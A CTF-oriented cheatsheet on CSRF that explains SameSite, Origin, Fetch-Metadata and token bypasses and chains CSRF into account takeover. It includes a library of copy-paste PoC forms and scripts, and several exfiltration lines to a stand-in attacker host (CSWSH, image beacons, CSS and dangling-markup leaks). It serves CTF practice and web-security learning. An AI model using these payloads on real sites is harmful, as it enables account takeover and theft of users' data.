# CSRF — Hard CTF Web Cheatsheet

> Offline reference for **hard** web-category CSRF challenges. Assumes you already know the 101. Focus: the **bot model**, **SameSite bypasses**, **token bypasses**, **Fetch-Metadata bypasses**, ready-to-paste PoCs, and **chaining** CSRF into ATO / XSS / read primitives.

> Golden rule of CTF CSRF: **plain CSRF almost never is the whole challenge.** The points are in (a) defeating a modern defense (SameSite / token / Fetch-Metadata / Origin check), and (b) chaining the forged request into a *read* or *takeover* so you can reach the flag.


## 0. The CTF mental model (read this first)

Nearly every CSRF challenge ships an **admin bot**: a headless Chrome (Puppeteer/Playwright) that logs in with a privileged cookie and **visits a URL you submit** ("Report to admin" / "Submit link"). The flag is one of:

| Flag location | What you must do |
| - | - |
| In the admin's account/profile/notes | Force admin to **reveal** it to you (CSRF → action that exposes data + a read channel) |
| Behind an admin-only action | Force admin to **perform** it (CSRF → e.g. `promote(you)`, `post(flag)`, `approve()`) |
| In the admin's cookie / CSRF token | **Leak** the secret back to you (needs a read primitive: CORS / XSS / XS-Leak / dangling markup) |
| In an internal/SSR page | Force admin's browser to fetch internal + exfil response |


So a CSRF challenge is really **3 sub-problems**:

1. **Delivery** — get the bot's browser to *issue* the request with its cookie (beat SameSite / Fetch-Metadata / Origin).

2. **Acceptance** — get the server to *accept* it (beat CSRF token / Content-Type / double-submit).

3. **Outcome** — turn it into reaching the flag (write-then-read, or pure write like self-promote).

Map every challenge to these three before touching a payload.

### Identification signals (how to know it's a CSRF challenge / where to hit)

- A **"report URL to admin"** box → a bot exists → CSRF / XSS / XS-Leak family.

- Session is in a **cookie** that's auto-sent (not `Authorization:` header, not JWT-in-localStorage).

- State-changing endpoints with **no token**, or a token that's **static / not bound to session**.

- `Set-Cookie` with **no `SameSite`** attribute, or `SameSite=None`, or `SameSite=Lax`.

- JSON endpoints that *also* accept `application/x-www-form-urlencoded`.

- Server checks `Origin`/`Referer` with a **sloppy regex** (substring match).

- A **method-override** library in use (Rails/Laravel/Symfony/Express `method-override`).

- A `Domain=.target.com` cookie + any subdomain you can write to (sibling/subdomain attack).


## 1. Preconditions checklist (all must hold, or you must create them)

```
\[ \] Auth lives in a cookie the browser sends automatically  
\[ \] Target endpoint changes state (or login/logout itself is the goal)  
\[ \] No unguessable token required  — OR token is leakable/removable/static  
\[ \] SameSite allows the cross-site send — OR you bypass it (Sec 2)  
\[ \] Origin/Referer/Fetch-Metadata checks pass or are bypassable (Sec 3,6)  
\[ \] You can host the exploit somewhere the bot will load (Sec 8)
```

If any line fails, the challenge is "make that line true." That's the puzzle.


## 2. SameSite — the heart of modern CTF CSRF

**Same-site = same registrable domain (eTLD+1), scheme-aware.** `a.target.com` ↔ `b.target.com` = **same-site**. `attacker.com` ↔ `target.com` = **cross-site**. (Different port/path/subdomain is still same-site. `http` vs `https` is *not* — "schemeful same-site".)

| Value | Sent on cross-site... | Notes |
| - | - | - |
| `Strict` | **never** | Not even on top-level GET navigation from attacker page |
| `Lax` | only **top-level navigation + safe method (GET/HEAD)** | NOT on POST, NOT on `img/iframe/fetch/XHR` subresources |
| `None` | **always** | Requires `Secure`. The classic "CSRF lives here." |
| *(absent)* | Chrome treats as **Lax** | …but with the **Lax+POST 2-minute window** (below) |


**Browser default matters.** The bot is almost always Chrome (Puppeteer), so assume **Lax-by-default** (Chrome 80+). Firefox does *not* enforce Lax-by-default for everyone — don't test your final exploit only in Firefox.

### 2.1 Lax+POST 2-minute window  ⭐ (very common in CTF)

Chrome's intervention: a cookie set **without** `SameSite` is Lax, **except** for the first **120 seconds** after it's set — during that window a **top-level cross-site POST** *will* send it.

**Exploit recipe:**

1. Force a **fresh `Set-Cookie`** on the victim (so the 2-min timer starts now).

   - Trigger a **login CSRF** / OAuth login / "refresh session" endpoint in one tab, then

   - **auto-submit your POST** within 120s in the same top-level flow.

2. Classic chain: `window.open(loginCsrfUrl)` → wait → top-level POST form auto-submits.

> Only works for cookies with **no** `SameSite` attribute (not explicit `Lax`/`Strict`).

### 2.2 Lax bypass via GET-accepting endpoint

If the state-changing endpoint also accepts **GET**, a top-level navigation sends the Lax cookie:

```
\<a href="https://target/account/email?email=attacker@evil.com"\>click\</a\>  
\<!-- or auto: --\> \<script\>location='https://target/account/email?email=attacker@evil.com'\</script\>
```

### 2.3 Lax bypass via **method override**  ⭐

Endpoint requires POST/PUT/DELETE, but the framework lets a **GET/POST carry the real method**:

| Framework | Override mechanism |
| - | - |
| Rails / Sinatra / Rack | hidden field `\_method=put` |
| Laravel / Symfony | hidden field `\_method=PUT` (or `?\_method=`) |
| Express `method-override` | `?\_method=DELETE` **or** header `X-HTTP-Method-Override` |
| Misc / Java | headers `X-HTTP-Method`, `X-Method-Override`, `X-HTTP-Method-Override` |


Top-level GET that *acts as* POST → Lax cookie is sent:

```
\<script\>location='https://target/account/email?\_method=POST&email=attacker@evil.com'\</script\>
```

(If the override needs a header, you can't set headers cross-site on a navigation — fall back to a same-site context, Sec 2.5.)

### 2.4 Strict / Lax bypass via **client-side (in-app) redirect gadget**  ⭐⭐

A **client-side redirect** (JS `location=`, meta-refresh, framework router) is just a *normal request* *from same-site context* — so **Strict/Lax cookies ARE sent**. Find a gadget on the target that redirects to an attacker-influenced path:

```
https://target/redirect?url=/account/email%3Femail%3Dattacker@evil.com  
https://target/post/next?path=/admin/promote%3Fuser%3Dme
```

You navigate cross-site to the gadget (top-level), the **gadget then issues the sensitive request** **from inside target.com**, so even `SameSite=Strict` cookies ride along.

- Look for: `?redirect=`, `?next=`, `?returnUrl=`, `?continue=`, SPA hash routers, `\<meta refresh\>`.

- **Open redirects that 302 server-side do NOT help** (still attacker-originated). You need the redirect to *originate inside* the target's own page/JS.

### 2.5 Strict/Lax bypass via **sibling subdomain** (same-site write surface)  ⭐⭐

SameSite only cares about **registrable domain**. If you get **any code execution / HTML hosting on a** **subdomain** of the target (XSS on `a.target.com`, a user-content subdomain, subdomain takeover, a "create your page" feature), requests from there to `b.target.com` are **same-site** → SameSite is *not a barrier at all* (even Strict). Common sources:

- A reflected/stored XSS or HTML-injection on *any* `\*.target.com`.

- A "host your profile/page" / user-content / sandbox subdomain.

- A dangling-DNS subdomain you can take over.

### 2.6 SameSite vs WebSockets

A cross-site **WS handshake** is a *subresource*-style GET → **Lax/Strict cookies are NOT sent**. So **CSWSH (Sec 7) needs `SameSite=None`** (or token-in-URL / no cookie auth). Don't burn time on CSWSH if the session cookie is Lax/Strict and the WS relies on it.


## 3. Origin / Referer / Fetch-Metadata bypasses (the "delivery" gate)

### 3.1 Referer / Origin sloppy-check bypasses

If the server validates `Referer`/`Origin` by **substring/regex** instead of exact host:

| Server check (buggy) | Bypass host |
| - | - |
| `contains "target.com"` | `target.com.attacker.com`, `attacker.com/target.com`, `attackertarget.com` |
| `startsWith "https://target.com"` | `https://target.com.attacker.com` |
| `endsWith "target.com"` | `eviltarget.com` |
| any subdomain of target | `anything.target.com` (if you have a write surface there) |


**Suppress** Referer entirely (when "no Referer is allowed"):

```
\<meta name="referrer" content="no-referrer"\>  
\<a rel="noreferrer" ...\>  \<!-- or Referrer-Policy header, or https→http downgrade --\>
```

**Forge `Origin: null`** (when server allow-lists `null`):

```
\<iframe sandbox="allow-scripts allow-forms allow-top-navigation"  
        srcdoc="\<form action=https://target/api method=POST\>\<input name=x value=y\>\</form\>\<script\>document.forms\[0\].submit()\</script\>"\>  
\</iframe\>
```

`data:` URL navigation and some cross-origin redirects also yield `Origin: null`.

### 3.2 Fetch-Metadata (`Sec-Fetch-\*`) bypasses  ⭐ (modern CTF defense)

Servers increasingly block CSRF with **Resource Isolation Policy** on these *browser-set, unforgeable* headers:

| Header | Top-level cross-site nav | img/iframe/fetch from attacker | Real user typed URL |
| - | - | - | - |
| `Sec-Fetch-Site` | `cross-site` | `cross-site` | `none` |
| `Sec-Fetch-Mode` | `navigate` | `no-cors`/`cors` | `navigate` |
| `Sec-Fetch-Dest` | `document` | `image`/`iframe`/`empty` | `document` |
| `Sec-Fetch-User` | `?1` *(only if user gesture)* | — | `?1` |


How challenges check, and how you beat it:

- **Blocks `Sec-Fetch-Site: cross-site`** → you must send from a **same-site context** (Sec 2.5 subdomain, or 2.4 in-app redirect gadget → request becomes `same-origin`/`same-site`).

- **Allows `Sec-Fetch-Site: none`** (thinks "user typed it, safe") → you usually can't forge `none` from a script; but some setups treat a missing header as safe → very old/odd clients, or a middlebox that strips it. Rarely the intended path.

- **Requires `Sec-Fetch-User: ?1`** (real gesture) → auto-submitting JS may omit it. Use a real click-through (clickjacking, Sec 9.6) to attach the user-activation bit.

- Same-origin server-side requests (SSRF, the in-app redirect gadget) carry `same-origin` → pass.

> Takeaway: against Fetch-Metadata, the winning move is almost always **"get same-site"** (subdomain write surface or in-app redirect gadget), not header forgery.


## 4. CSRF token bypasses (the "acceptance" gate)

Try in this order — cheapest first:

1. **Remove the token entirely.** Delete the `csrf` param/header. Many checks only validate *if present*.

2. **Empty token.** `csrf=` — some compare `if token != stored` but stored is also empty for new session.

3. **Use your OWN token.** If the token isn't **bound to the victim's session**, grab a valid token from your account and paste it — it validates for anyone.

4. **Static / global token.** Token identical across users/sessions → just hardcode it.

5. **Method swap drops the check.** Token enforced on `POST` but endpoint also serves `GET`/`PUT`.

6. **Different endpoint, same action.** REST has a token but **GraphQL / legacy / mobile API** doesn't.

7. **Predictable token.** Sequential, timestamp, `md5(userid)`, base64 of known data → compute it.

8. **Leak the token** (needs a read primitive):

   - **CORS misconfig** → fetch the form page, read the token, then submit (Sec 5).

   - **XSS** anywhere same-origin → read `document` / `meta\[name=csrf-token\]`.

   - **Dangling markup / CSS exfil** → leak token rendered in HTML (Sec 9.7).

   - **Referer leak** → token in a URL that leaks via `Referer` to attacker.

   - **`window.name` / `postMessage` / `iframe`** read if framing allowed and same-origin.

9. **Double-submit cookie defeat via cookie injection / tossing**  ⭐ (Sec 4.1).

10. **Token tied to a different account state** — e.g. checked against the cookie account, but you perform a **login CSRF** first so victim is in *your* account whose token you know, then the sensitive write lands... (usually only useful for "save victim data into attacker acct" goals).

### 4.1 Double-submit cookie bypass (cookie tossing/injection)  ⭐⭐

Defense: `csrf` value in **body** must equal `csrf` value in **cookie**. If the attacker can **set the** **cookie**, they set both sides to a known value → bypass. Ways to write a cookie onto the victim:

- **Subdomain cookie injection**: any `\*.target.com` you control (XSS, user-content, HTML injection) can set `Set-Cookie: csrf=KNOWN; Domain=.target.com; Path=/` → overrides the parent's cookie.

- **Cookie tossing**: a sibling `evil.target.com` sets a `Path=/` cookie that shadows the legit one (cookies aren't origin-isolated; browser sends both, server often reads the attacker's).

- **CRLF / response-splitting** gadget that injects `Set-Cookie`.

- **Meta/JS** `document.cookie='csrf=KNOWN'` from any same-site page.

Then your CSRF form carries `csrf=KNOWN` and the cookie also says `csrf=KNOWN` → server's compare passes.


## 5. Content-Type tricks & JSON CSRF (the "acceptance" gate, pt 2)

**CORS-"simple" request Content-Types** (no preflight cross-site): `application/x-www-form-urlencoded`, `multipart/form-data`, `text/plain`.

### 5.1 Server reads JSON but doesn't enforce `Content-Type`

Just send urlencoded/multipart — the JSON parser or body-parser often still accepts it.

### 5.2 Force a JSON body with an HTML form (`text/plain` trick)  ⭐

```
\<form action="https://target/api/role" method="POST" enctype="text/plain"\>  
  \<input name='\{"role":"admin","ignore":"' value='"\}'\>  
\</form\>  
\<script\>document.forms\[0\].submit()\</script\>
```

The browser serializes `name=value` as `name` + `=` + `value`, producing the raw body:

```
\{"role":"admin","ignore":"="\}
```

Valid JSON; the stray `=` lands in a throwaway key. Works when the server accepts `text/plain` (or ignores Content-Type) and parses the body as JSON.

### 5.3 When a real JSON Content-Type is required

Cross-site you **cannot** set `Content-Type: application/json` without triggering a **preflight** (and the server must answer the preflight permissively). So either:

- The server **doesn't require** JSON CT → use 5.1/5.2.

- The server's **CORS is misconfigured** to allow your origin + `Content-Type` on preflight → then a credentialed `fetch` works (and you can also *read* the response → leak tokens, Sec 6).

- You have a **same-site** JS context (Sec 2.5) → set any header freely.


## 6. CORS-assisted CSRF (read + write = ATO)

Misconfig signals (test with `Origin: https://evil.com`):

```
Access-Control-Allow-Origin: https://evil.com      (reflected)  
Access-Control-Allow-Credentials: true
```

or `ACAO: null` + you produce `Origin: null` (Sec 3.1 sandbox iframe).

If reflected-origin + credentials:

```
fetch('https://target/account', \{credentials:'include'\})  
  .then(r=\>r.text())  
  .then(html=\>\{  
     const token = html.match(/name="csrf" value="(\[^"\]+)"/)\[1\];   // leak token  
     return fetch('https://target/account/email', \{                // forge with it  
       method:'POST', credentials:'include',  
       headers:\{'Content-Type':'application/x-www-form-urlencoded'\},  
       body:'csrf='+token+'&email=attacker@evil.com'\});  
  \});
```

This is the cleanest CSRF→ATO bridge: **read the token, then spend it.** Also lets you read the flag directly if it's on a page the admin can see.


## 7. Cross-Site WebSocket Hijacking (CSWSH)

When the WS auth = the session **cookie** and cookie is **`SameSite=None`/absent-but-None-like** (or auth is a token **in the URL** that you don't even need to know):

```
\<script\>  
const ws = new WebSocket('wss://target/chat');           // cookie auto-attaches  
ws.onopen  = () =\> ws.send(JSON.stringify(\{cmd:'history'\}));  
ws.onmessage = e =\> fetch('https://attacker/exfil?d='+encodeURIComponent(e.data));  
\</script\>
```

- No SameSite protection historically; modern Chrome applies Lax to the handshake → **needs None**.

- No CSRF token on the upgrade in most setups.

- Use to **read** admin chat/state (often where the flag is) *and* to **send** privileged commands.

- Always check `Origin` enforcement on the handshake — if absent, you win.


## 8. The CTF bot & hosting your exploit

**Where to host so the bot loads it:**

- Your own server / VPS, `ngrok`, `webhook.site`, a paste/`gist`, GitHub Pages, `requestbin`.

- If the bot only follows **same-site** links (or Fetch-Metadata forces same-site), you must host on a **`\*.target.com`** surface (Sec 2.5): user-content subdomain, an HTML-injection page, an uploaded file served on a target subdomain, a note/profile that renders HTML.

**Exfil channels** (to get the secret back):

- HTTP to your server: `new Image().src='https://attacker/?'+btoa(data)` (fire-and-forget, no CORS).

- `fetch(url,\{mode:'no-cors'\})`, `navigator.sendBeacon`, form POST to your server.

- **Burp Collaborator** / DNS for blind cases.

- `\<img\>`/CSS for dangling-markup leaks (Sec 9.7).

**Bot gotchas:**

- Bot has a **short timeout** — make the page act on `onload`, no clicks needed (unless you need a user gesture for `Sec-Fetch-User`).

- Bot Chrome is **fresh each visit** — your 2-min Lax window starts at *its* login, so trigger the login/refresh yourself inside the visit.

- Bot may **block popups** — prefer `\<iframe\>`/auto-submit form over `window.open` when possible, or use `target=\_blank` form submit.

- Check whether bot visits **once** or polls — affects multi-step chains.


## 9. Chaining CSRF with other bugs (where hard points live)

### 9.1 CSRF → email/password change → **ATO**

Forge the "change email" or "change password" (if no current-password needed) → reset → own the acct. Most common "outcome" for a CSRF challenge.

### 9.2 CSRF → store a **Stored XSS** as the admin

CSRF posts an XSS payload into a field the admin (or everyone) later renders → XSS executes in admin context → read flag / steal cookie / full ATO. Turns a *write-only* CSRF into a *read* primitive.

### 9.3 CSRF → trigger a **Self-XSS**

If the app has a self-XSS (only fires in your own account), use CSRF to **deliver the payload into the** **victim's account**, converting self-XSS into a real XSS.

### 9.4 **Login CSRF** (victim logged into *attacker's* account)

Uses:

- Victim's actions/data (uploads, payment, the flag they paste) get saved to **your** account → you read it.

- **Set up the Lax+POST window** (Sec 2.1) by forcing a fresh `Set-Cookie`.

- **Session fixation** when combined with a fixate primitive.

### 9.5 CSRF + **open redirect / Referer** → token theft

Token in a URL or page → bounce the admin through an open redirect to your domain → token arrives in `Referer` / query → reuse it.

### 9.6 CSRF + **clickjacking** (when a user gesture or UI confirmation is required)

Frame the target, trick the admin into a real click → supplies `Sec-Fetch-User: ?1` and/or satisfies a "confirm" step, while your overlay drives the sensitive action.

```
\<style\>iframe\{opacity:.0001;position:absolute;top:-Npx;left:-Mpx;width:2000px;height:2000px\}\</style\>  
\<iframe src="https://target/account"\>\</iframe\>  
\<button style="position:absolute;..."\>Win a prize\</button\>  \<!-- aligned over the real button --\>
```

### 9.7 CSRF + **dangling-markup / CSS** → leak token without JS

When XSS is filtered but HTML injection isn't, leak a token rendered later in the page:

```
\<img src='https://attacker/leak?x=        \<!-- unclosed: swallows page HTML incl the token --\>  
\<!-- or CSS attribute-selector exfil: --\>  
\<style\>input\[name=csrf\]\[value^="a"\]\{background:url(https://attacker/?a)\}\</style\>  \<!-- char by char --\>
```

### 9.8 CSRF + **cache poisoning / deception**

Force the admin to request a URL that **caches** your CSRF/XSS response under a key other users hit, or that caches the admin's authenticated (flag-bearing) response to a public key you can then fetch.

### 9.9 CSRF + **GraphQL**

GraphQL mutation often **lacks** the REST CSRF token, and accepts `application/x-www-form-urlencoded` or `?query=` GET → straight CSRF on `mutation \{ promote(...) \}`. Also try **batched** queries.

### 9.10 CSRF + **file upload**

Forge an avatar/file change to upload **HTML/SVG** that's served same-origin → stored XSS → read flag.


## 10. PoC template library (copy-paste)

### 10.1 Auto-submit POST form (the workhorse)

```
\<!DOCTYPE html\>\<html\>\<body\>  
\<form id="f" action="https://target/account/email" method="POST"\>  
  \<input name="email" value="attacker@evil.com"\>  
  \<input name="csrf"  value="LEAKED\_OR\_REMOVED"\>  
\</form\>  
\<script\>document.getElementById('f').submit()\</script\>  
\</body\>\</html\>
```

### 10.2 GET CSRF (Lax-friendly, fires on load)

```
\<img src="https://target/account/email?email=attacker@evil.com"\>  
\<!-- or top-level (sends Lax cookie): --\>  
\<script\>location='https://target/account/email?email=attacker@evil.com'\</script\>
```

### 10.3 JSON via `text/plain`

```
\<form action="https://target/api" method="POST" enctype="text/plain"\>  
  \<input name='\{"email":"attacker@evil.com","x":"' value='"\}'\>  
\</form\>\<script\>document.forms\[0\].submit()\</script\>
```

### 10.4 Method-override (Lax bypass)

```
\<script\>location='https://target/account/email?\_method=POST&email=attacker@evil.com'\</script\>
```

### 10.5 Lax+POST 2-minute window (login-refresh → POST)

```
\<!-- step 1: force fresh Set-Cookie in a top-level tab --\>  
\<iframe src="https://target/oauth/login?...redirect..." style="display:none"\>\</iframe\>  
\<script\>  
setTimeout(()=\>\{                       // step 2: within 120s, top-level POST  
  const f=document.createElement('form');  
  f.method='POST'; f.action='https://target/account/email';  
  f.innerHTML='\<input name=email value=attacker@evil.com\>';  
  document.body.appendChild(f); f.submit();  
\}, 3000);  
\</script\>
```

### 10.6 In-app redirect gadget (Strict bypass)

```
\<script\>  
// the gadget runs the sensitive request from INSIDE target.com → Strict cookie sent  
location='https://target/redirect?url='+encodeURIComponent('/account/email?email=attacker@evil.com');  
\</script\>
```

### 10.7 Origin: null (sandboxed iframe)

```
\<iframe sandbox="allow-scripts allow-forms allow-top-navigation" srcdoc='  
  \<form id=f action="https://target/api" method="POST"\>\<input name=x value=y\>\</form\>  
  \<script\>f.submit()\<\\/script\>'\>\</iframe\>
```

### 10.8 CORS read→write (token leak + ATO)  — see Sec 6 snippet.

### 10.9 CSWSH  — see Sec 7 snippet.

### 10.10 Multipart (when endpoint wants multipart / to dodge filters)

```
\<form action="https://target/upload" method="POST" enctype="multipart/form-data"\>  
  \<input name="file" type="hidden" value="..."\>  
\</form\>\<script\>document.forms\[0\].submit()\</script\>
```


## 11. Decision tree (run top-down per challenge)

```
Is auth a cookie auto-sent by browser? ── no ──\> not classic CSRF (look for token in header/localStorage)  
        │ yes  
        ▼  
What is SameSite on the session cookie?  
  None  ─────────────\> cross-site send works; go to TOKEN gate (Sec 4/5)  
  absent ───────────\> Lax-default; try GET/method-override; else Lax+POST 2-min window (2.1)  
  Lax   ─────────────\> need top-level GET / method-override (2.2/2.3) OR in-app redirect (2.4) OR subdomain (2.5)  
  Strict ───────────\> in-app redirect gadget (2.4) OR sibling subdomain write surface (2.5) — only real paths  
        │ (delivery solved)  
        ▼  
Origin/Referer/Sec-Fetch checked?  
  Referer/Origin substring ─\> spoof host / null origin / suppress referer (3.1)  
  Sec-Fetch-Site cross-site blocked ─\> must become same-site (2.4 / 2.5)  
        │ (gate passed)  
        ▼  
CSRF token required?  
  no  ─\> fire PoC  
  yes ─\> remove / reuse-own / static / method-swap / other-endpoint / predict / LEAK (CORS,XSS,dangling) /  
         double-submit→cookie-tossing (4.1)  
        │ (acceptance solved)  
        ▼  
Does the forged WRITE reach the flag?  
  yes (self-promote / post flag / change-email→ATO) ─\> done  
  no  ─\> chain to a READ: CSRF→stored XSS (9.2), CORS read (6), CSWSH (7), login-CSRF data capture (9.4),  
         dangling-markup token/flag leak (9.7), cache (9.8)
```


## 12. Defense → bypass quick map (know what you're breaking)

| Defense you see | Primary bypass |
| - | - |
| `SameSite=Lax`/default | GET endpoint, `\_method` override, in-app redirect gadget, Lax+POST 2-min, subdomain |
| `SameSite=Strict` | in-app client-side redirect gadget, sibling-subdomain write surface |
| `SameSite=None` | nothing needed for delivery — attack the token/CT |
| Synchronizer token | remove / reuse-own / static / leak (CORS/XSS/dangling) / wrong endpoint |
| Double-submit cookie | cookie injection / tossing from subdomain (4.1) |
| `Origin`/`Referer` check | substring/regex spoof, `null` origin, suppress Referer |
| Fetch-Metadata (`Sec-Fetch-\*`) | become same-site (subdomain / in-app redirect); user-gesture via clickjacking |
| Custom header required (`X-Requested-With`) | can't set cross-site → need same-site JS (subdomain) or CORS allow |
| Content-Type `application/json` enforced | `text/plain` JSON trick (if CT not strict) / CORS / same-site |
| Captcha / re-auth / current-password | usually means "not the CSRF path" — pivot to another endpoint |



## 13. Recent hard-CTF CSRF archetypes (2023–2025) & ideas

These are the recurring "shapes" of recent hard web challenges — build your practice cases from them:

1. **"Lax-default, POST-only email change."** Intended path = **method override** (`\_method`) *or* the **Lax+POST 2-min window** via a login/refresh CSRF. Tests whether you know GET-context tricks.

2. **"SameSite=Strict, but there's a `?next=` redirect."** Intended path = **client-side in-app** **redirect gadget** (2.4) to issue the sensitive request from same-site context. The whole challenge is *finding the gadget*.

3. **"Double-submit cookie + a `\*.target.com` notes/preview subdomain."** Intended path = **cookie** **tossing** from the subdomain to fix the CSRF cookie (4.1), then submit. Combines XSS/HTML-injection recon with CSRF.

4. **"Fetch-Metadata `Sec-Fetch-Site: same-origin` enforced."** Intended path = get **same-site**: either a subdomain write surface or an in-app redirect; header forgery won't work. The puzzle is realizing you can't forge `Sec-Fetch-\*` and must change *context*.

5. **"Admin chat over WebSocket, `SameSite=None`."** Intended path = **CSWSH** to read the chat where the flag is dropped. Watch for missing `Origin` check on the handshake.

6. **"JSON API, no CT enforcement."** Intended path = **`text/plain` JSON form** (5.2) → mutate role / email. Sometimes paired with a **GraphQL** mutation that skips the REST token (9.9).

7. **"CORS reflects Origin + credentials."** Intended path = **read the CSRF token (or the flag page)** cross-origin, then forge — the CSRF→ATO bridge (Sec 6). Often disguised as a CORS challenge.

8. **"Write-only CSRF, flag is in admin's private notes."** Intended path = **CSRF → store XSS** (9.2) or **CSRF → make a note public**, then read. The trick is recognizing you need a *read*, not just a write.

9. **"OAuth + logout CSRF."** Intended path = logout CSRF then OAuth auto-login = fresh cookie = re-opens the Lax-default / fixation window with minimal interaction.

10. **"Cookie set without SameSite *only* during a brief admin action."** Time the **2-min window** against the bot's own login inside its visit (Sec 8 bot gotchas).

> Practice sources to mirror these: **PortSwigger Web Security Academy CSRF labs** (esp. *SameSite Lax* *bypass via method override*, *via cookie refresh*, *Strict bypass via client-side redirect*, *double-submit*), then archived hard web challs from **DiceCTF / corCTF / SekaiCTF / HITCON / hxp /** **justCTF**. Re-solve them mapping each to the decision tree (Sec 11).


## 14. Pre-attack recon checklist (do this fast, every challenge)

```
\[ \] Read every Set-Cookie: note SameSite, Secure, HttpOnly, Domain, Path, expiry  
\[ \] List all state-changing endpoints; for each note: method, token?, Content-Type, GET-also?  
\[ \] Probe Origin/Referer handling: send junk + cross-origin, watch for accept/reject  
\[ \] Probe Sec-Fetch-\* enforcement: does removing them or cross-site nav get blocked?  
\[ \] Hunt redirect gadgets: ?next= ?url= ?redirect= ?returnUrl= ?continue=, SPA routers, meta-refresh  
\[ \] Hunt a \*.target.com write surface: user content, uploads, notes, preview, subdomains  
\[ \] Test CORS: Origin: https://evil.com → check ACAO/ACAC reflection  
\[ \] Find the read path to the flag BEFORE building the write (outcome \> delivery)  
\[ \] Identify the bot: when it logs in, how long it stays, popups allowed?, same-site-only?
```


## 15. One-liners & gotchas

- **Lax ≠ safe.** Top-level GET still rides Lax. Always check if the action has a GET form.

- **No SameSite attribute ≠ None.** It's Lax-default **with** the 2-min POST window — different bypass.

- **Strict has exactly two real bypasses in CTF:** in-app redirect gadget, and same-site write surface.

- **You can't forge `Sec-Fetch-\*` or a custom header cross-site** — change *context* (get same-site).

- **The token you need might be readable** — check CORS/XSS/dangling before assuming it's unguessable.

- **Most CSRF challenges need a READ at the end** — plan the exfil/leak first, the forge second.

- **Test the final exploit in the bot's browser (Chrome)**, not Firefox — SameSite defaults differ.

- **Popups may be blocked** — prefer auto-submit forms / iframes over `window.open`.


### Sources / further reading

- PortSwigger — [Bypassing SameSite restrictions](https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions)

- HackTricks — [CSRF](https://book.hacktricks.xyz/pentesting-web/csrf-cross-site-request-forgery)

- OWASP — [CSRF Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)

- Renwa — [Bypass SameSite Lax-default & get CSRF](https://medium.com/@renwa/bypass-samesite-cookies-default-to-lax-and-get-csrf-343ba09b9f2b)

- PortSwigger lab — [SameSite Lax bypass via method override](https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions/lab-samesite-lax-bypass-via-method-override) · [via cookie refresh](https://portswigger.net/web-security/csrf/bypassing-samesite-restrictions/lab-samesite-strict-bypass-via-cookie-refresh)

